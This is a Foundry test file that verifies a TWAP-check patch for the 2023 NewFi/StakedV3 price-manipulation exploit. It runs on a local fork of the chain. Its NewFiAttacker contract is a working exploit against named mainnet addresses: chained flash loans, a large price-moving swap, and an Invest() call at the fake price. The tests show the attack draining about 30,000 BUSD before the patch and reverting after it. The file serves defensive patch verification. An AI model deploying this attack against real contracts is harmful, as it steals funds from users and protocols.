// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NewFi / StakedV3 (Jul 2023) price manipulation.
//
// The fix (patch/fix.diff): StakedV3.Swap() calls checkPrice(id) before every internal
// swap. checkPrice reads the pool's 30-minute TWAP tick with observe() and reverts with
// "Staked::price deviates from TWAP" when the spot tick is further from it than the
// project's slippage setting (point = 1% = 100 ticks). The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain contract's
// exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-NewFi_exp --match-path test/NewFi_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakeV3PairFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IV3Router {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }
    function exactInput(ExactInputParams calldata params) external payable returns (uint256 amountOut);
}

interface IStakedV3 {
    function Invest(uint256 id, uint256 amount, uint256 quoteAmount, uint256 investType, uint256 cycle, uint256 deadline)
        external
        payable;
    function assets() external view returns (address);
    function lpRate(uint256 id) external view returns (uint256);
}

interface IQuoterV2 {
    function quoteExactInput(bytes memory path, uint256 amountIn)
        external
        returns (uint256 amountOut, uint160[] memory, uint32[] memory, uint256);
}

interface IAssets {
    function asset(address user, uint256 pid, address token) external view returns (uint256);
}

interface IPoolSlot0 {
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint32, bool);
    function observe(uint32[] calldata secondsAgos) external view returns (int56[] memory, uint160[] memory);
}

IERC20Like constant BUSD = IERC20Like(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IV3Router constant ROUTER = IV3Router(0x13f4EA83D0bd40E75C8222255bc855a974568Dd4);
IPancakeV3PairFlash constant PAIR1 = IPancakeV3PairFlash(0x22536030B9cE783B6Ddfb9a39ac7F439f568E5e6);
IPancakeV3PairFlash constant PAIR2 = IPancakeV3PairFlash(0x85FAac652b707FDf6907EF726751087F9E0b6687);
IPancakeV3PairFlash constant PAIR3 = IPancakeV3PairFlash(0x369482C78baD380a036cAB827fE677C1903d1523);
IStakedV3 constant STAKED = IStakedV3(0xB8dC09Eec82CaB2E86C7EdC8DD5882dd92d22411);
address constant POOL = 0x4f3126d5DE26413AbDCF6948943FB9D0847d9818; // USDT/BUSD 0.01% V3 pool
address constant MASTERCHEF = 0x556B9306565093C855AEA9AE92A594704c2Cd59e;
address constant POSITION_MANAGER = 0x46A15B0b27311cedF172AB29E4f4766fbE7F4364;
IQuoterV2 constant QUOTER = IQuoterV2(0xB048Bbc1Ee6b733FFfCFb9e9CeF7375518e25997);

/// The DeFiHackLabs attack from test/NewFi_exp.sol, moved into its own contract so it can
/// run against both versions. Same flash loans, same swaps, same Invest() call.
contract NewFiAttacker {
    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        BUSD.approve(address(ROUTER), type(uint256).max);
        BUSD.approve(address(STAKED), type(uint256).max);
        PAIR1.flash(address(this), 0, BUSD.balanceOf(address(PAIR1)), abi.encode(BUSD.balanceOf(address(PAIR1))));
    }

    function pancakeV3FlashCallback(uint256, uint256 amount1, bytes calldata data) external {
        if (msg.sender == address(PAIR1)) {
            PAIR2.flash(address(this), 0, BUSD.balanceOf(address(PAIR2)), abi.encode(BUSD.balanceOf(address(PAIR2))));
            BUSD.transfer(address(PAIR1), abi.decode(data, (uint256)) + amount1);
        } else if (msg.sender == address(PAIR2)) {
            PAIR3.flash(address(this), 0, BUSD.balanceOf(address(PAIR3)), abi.encode(BUSD.balanceOf(address(PAIR3))));
            BUSD.transfer(address(PAIR2), abi.decode(data, (uint256)) + amount1);
        } else if (msg.sender == address(PAIR3)) {
            _swap(address(BUSD), address(USDT), 12_000_000 ether);
            STAKED.Invest(2, 1 ether, 2, 1, 7, block.timestamp + 1000);
            _swap(address(USDT), address(BUSD), USDT.balanceOf(address(this)));
            BUSD.transfer(address(PAIR3), abi.decode(data, (uint256)) + amount1);
        }
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        ROUTER.exactInput(
            IV3Router.ExactInputParams(abi.encodePacked(tokenIn, uint24(100), tokenOut), address(this), amountIn, 0)
        );
    }
}

contract NewFiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb8dc09eec82cab2e86c7edc8dd5882dd92d22411.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_043_573);
        vm.label(address(STAKED), "StakedV3");
        vm.label(POOL, "USDT/BUSD pool");
        // The pool's TWAP observation ring (observations[0..27] = slots 0x9..0x24). The
        // vulnerable run never reads it, so the sparse fork dump holds only slots 0x1f and
        // 0x20. These are the real values at block 30,043,573 (cast storage <pool> <slot>
        // --block 30043573), the same values the Playground overlay's storageOverrides set.
        vm.store(POOL, bytes32(uint256(0x9)), bytes32(uint256(0x0100000000000000000000d98d929d115a85d3670300000001c4a51464b53ad2)));
        vm.store(POOL, bytes32(uint256(0xa)), bytes32(uint256(0x0100000000000000000000d98d929d118e8cab106800000001c4a5ce64b53b2f)));
        vm.store(POOL, bytes32(uint256(0xb)), bytes32(uint256(0x0100000000000000000000d98d929d11ec3a8d42d500000001c4a72a64b53bdd)));
        vm.store(POOL, bytes32(uint256(0xc)), bytes32(uint256(0x0100000000000000000000d98d929d12655d9beb8100000001c4a8ec64b53cbe)));
        vm.store(POOL, bytes32(uint256(0xd)), bytes32(uint256(0x0100000000000000000000d98d929d128a83aad01700000001c4a97664b53d03)));
        vm.store(POOL, bytes32(uint256(0xe)), bytes32(uint256(0x0100000000000000000000d98d929d12f51d66719500000001c4ab0264b53dc9)));
        vm.store(POOL, bytes32(uint256(0xf)), bytes32(uint256(0x0100000000000000000000d98d929d134f9053559a00000001c4ac5264b53e71)));
        vm.store(POOL, bytes32(uint256(0x10)), bytes32(uint256(0x0100000000000000000000d98d929d13edd972902500000001c4ae9e64b53f97)));
        vm.store(POOL, bytes32(uint256(0x11)), bytes32(uint256(0x0100000000000000000000d98d929d15902cfcc6fe00000001c4b4b064b542a0)));
        vm.store(POOL, bytes32(uint256(0x12)), bytes32(uint256(0x0100000000000000000000d98d929d15d5a0a9fde200000001c4b5b264b54321)));
        vm.store(POOL, bytes32(uint256(0x13)), bytes32(uint256(0x0100000000000000000000d98d929d17477fc7cef500000001c4bb1064b545d0)));
        vm.store(POOL, bytes32(uint256(0x14)), bytes32(uint256(0x0100000000000000000000d98d929d1752cdf0dced00000001c4bb3a64b545e5)));
        vm.store(POOL, bytes32(uint256(0x15)), bytes32(uint256(0x0100000000000000000000d98d929d17731af8b93500000001c4bbb264b54621)));
        vm.store(POOL, bytes32(uint256(0x16)), bytes32(uint256(0x0100000000000000000000d98d929d1796a2e7d59900000001c4bc3664b54663)));
        vm.store(POOL, bytes32(uint256(0x17)), bytes32(uint256(0x0100000000000000000000d98d929d17ba2ad71dd300000001c4bcba64b546a5)));
        vm.store(POOL, bytes32(uint256(0x18)), bytes32(uint256(0x0100000000000000000000d98d929d17d8da6ba63100000001c4bd2c64b546de)));
        vm.store(POOL, bytes32(uint256(0x19)), bytes32(uint256(0x0100000000000000000000d98d929d17e7637c2c7600000001c4bd6264b546f9)));
        vm.store(POOL, bytes32(uint256(0x1a)), bytes32(uint256(0x0100000000000000000000d98d929d180342bcd76a00000001c4bdce64b5472f)));
        vm.store(POOL, bytes32(uint256(0x1b)), bytes32(uint256(0x0100000000000000000000d98d929d1811325d32e000000001c4be0464b5474a)));
        vm.store(POOL, bytes32(uint256(0x1c)), bytes32(uint256(0x0100000000000000000000d98d929d18a65d2e1cc400000001c4c04664b5486b)));
        vm.store(POOL, bytes32(uint256(0x1d)), bytes32(uint256(0x0100000000000000000000d98d929d18c9fa72aa4800000001c4c0d064b548b0)));
        vm.store(POOL, bytes32(uint256(0x1e)), bytes32(uint256(0x0100000000000000000000d98d929d18d344dd502500000001c4c0f464b548c2)));
        vm.store(POOL, bytes32(uint256(0x21)), bytes32(uint256(0x0100000000000000000000d98d929d1072eb86c6ad00000001c4a1d864b53934)));
        vm.store(POOL, bytes32(uint256(0x22)), bytes32(uint256(0x0100000000000000000000d98d929d10fc89fcdddf00000001c4a3c464b53a2a)));
        vm.store(POOL, bytes32(uint256(0x23)), bytes32(uint256(0x0100000000000000000000d98d929d1117643966ed00000001c4a42464b53a5a)));
        vm.store(POOL, bytes32(uint256(0x24)), bytes32(uint256(0x0100000000000000000000d98d929d111fc86c524600000001c4a44264b53a69)));
    }

    function _applyPatch() internal {
        vm.etch(address(STAKED), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _position() internal view returns (uint256 tokenId, uint128 liquidity) {
        (bool okPool, bytes memory pool) = address(STAKED).staticcall(abi.encodeWithSignature("pools(uint256)", 2));
        require(okPool, "pools");
        assembly {
            tokenId := mload(add(pool, 0x120)) // 9th return word: tokenId
        }
        (bool ok, bytes memory ret) =
            MASTERCHEF.staticcall(abi.encodeWithSignature("userPositionInfos(uint256)", tokenId));
        require(ok, "userPositionInfos");
        liquidity = uint128(uint256(bytes32(ret)));
    }

    /// Control: on the original code the same attack nets ~30,473 BUSD.
    function test_vulnerable_exploitProfits() public {
        (uint256 tokenIdBefore, uint128 liqBefore) = _position();
        NewFiAttacker attacker = new NewFiAttacker();
        attacker.run();
        uint256 profit = BUSD.balanceOf(address(attacker));
        (uint256 tokenIdAfter,) = _position();
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_uint("vulnerable: position tokenId before", tokenIdBefore);
        emit log_named_uint("vulnerable: position liquidity before", liqBefore);
        emit log_named_uint("vulnerable: position tokenId after (re-minted)", tokenIdAfter);
        assertGt(profit, 30_000 ether, "vulnerable StakedV3 should be drained");
        assertTrue(tokenIdAfter != tokenIdBefore, "position was removed and re-minted at the fake price");
    }

    /// The patched contract: the same attack reverts and StakedV3 keeps its position.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 tokenIdBefore, uint128 liqBefore) = _position();
        uint256 stakedBusdBefore = BUSD.balanceOf(address(STAKED));
        uint256 stakedUsdtBefore = USDT.balanceOf(address(STAKED));

        uint32[] memory secondsAgos = new uint32[](2);
        secondsAgos[0] = 1800;
        (int56[] memory cum,) = IPoolSlot0(POOL).observe(secondsAgos);
        emit log_named_int("patched: pool 30-min TWAP tick (the patch's reference)", (cum[1] - cum[0]) / 1800);

        NewFiAttacker attacker = new NewFiAttacker();
        vm.expectRevert(bytes("Staked::price deviates from TWAP"));
        attacker.run();

        (uint256 tokenIdAfter, uint128 liqAfter) = _position();
        emit log_named_decimal_uint("patched: attacker BUSD", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_uint("patched: position tokenId", tokenIdAfter);
        emit log_named_uint("patched: position liquidity", liqAfter);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(tokenIdAfter, tokenIdBefore, "position untouched");
        assertEq(liqAfter, liqBefore, "liquidity untouched");
        assertEq(BUSD.balanceOf(address(STAKED)), stakedBusdBefore, "StakedV3 BUSD unchanged");
        assertEq(USDT.balanceOf(address(STAKED)), stakedUsdtBefore, "StakedV3 USDT unchanged");
    }

    /// MasterChefV3's standing approvals to the position manager. increaseLiquidity needs
    /// them; the vulnerable run never reads them, so the sparse fork dump lacks them. These are
    /// the real allowances at block 30,043,573 (cast call <token> allowance(masterChef, npm)).
    function _restoreMasterChefApprovals() internal {
        vm.startPrank(MASTERCHEF);
        USDT.approve(POSITION_MANAGER, 115792089237316195423570985008687907853269984665640397755196577636368122777288);
        BUSD.approve(POSITION_MANAGER, 115792089237316195423570985008687907853269984665640268379671364933801534062505);
        vm.stopPrank();
    }

    /// quoteAmount as a front end computes it: the BUSD share lpRate() will swap once the
    /// deposit has arrived (lpRate is linear in the balance), priced by QuoterV2.
    function _frontEndQuote(uint256 amount) internal returns (uint256 quote) {
        uint256 bal = BUSD.balanceOf(address(STAKED));
        uint256 swapIn = STAKED.lpRate(2) * (bal + amount) / bal;
        (quote,,,) = QUOTER.quoteExactInput(abi.encodePacked(address(BUSD), uint24(100), address(USDT)), swapIn);
        emit log_named_decimal_uint("patched: BUSD the deposit swaps", swapIn, 18);
        emit log_named_decimal_uint("patched: quoted USDT", quote, 18);
    }

    /// true if the pool emitted a Swap whose recipient is StakedV3 (its internal swap ran)
    function _stakedSwapped() internal returns (bool swapped) {
        Vm.Log[] memory logs = vm.getRecordedLogs();
        bytes32 swapTopic = keccak256("Swap(address,address,int256,int256,uint160,uint128,int24,uint128,uint128)");
        for (uint256 i; i < logs.length; i++) {
            if (
                logs[i].emitter == POOL && logs[i].topics[0] == swapTopic
                    && address(uint160(uint256(logs[i].topics[2]))) == address(STAKED)
            ) swapped = true;
        }
    }

    /// The patch keeps deposits working: at the honest price an Invest() runs the internal
    /// swap through the new TWAP check, adds the funds to the farmed position and books the
    /// user's deposit.
    function test_patched_investAtFairPriceStillWorks() public {
        _applyPatch();
        _restoreMasterChefApprovals();
        (, int24 tick,,,,,) = IPoolSlot0(POOL).slot0();
        emit log_named_int("patched: pool tick at the fork block", tick);

        address user = makeAddr("user");
        uint256 amount = 1_000 ether;
        deal(address(BUSD), user, amount);
        IAssets assets = IAssets(STAKED.assets());
        uint256 bookedBefore = assets.asset(user, 2, address(BUSD));
        (uint256 tokenIdBefore, uint128 liqBefore) = _position();
        uint256 quote = _frontEndQuote(amount);

        vm.recordLogs();
        vm.startPrank(user);
        BUSD.approve(address(STAKED), amount);
        STAKED.Invest(2, amount, quote, 1, 7, block.timestamp + 1000);
        vm.stopPrank();
        assertTrue(_stakedSwapped(), "the internal swap ran and passed the TWAP check");

        (uint256 tokenIdAfter, uint128 liqAfter) = _position();
        uint256 booked = assets.asset(user, 2, address(BUSD)) - bookedBefore;
        emit log_named_decimal_uint("patched: deposit booked for the user (BUSD)", booked, 18);
        emit log_named_uint("patched: position liquidity before", liqBefore);
        emit log_named_uint("patched: position liquidity after", liqAfter);
        assertEq(BUSD.balanceOf(user), 0, "deposit taken");
        assertEq(booked, amount, "deposit booked");
        assertEq(tokenIdAfter, tokenIdBefore, "same farmed position");
        assertGt(liqAfter, liqBefore, "liquidity added to the position");
    }
}
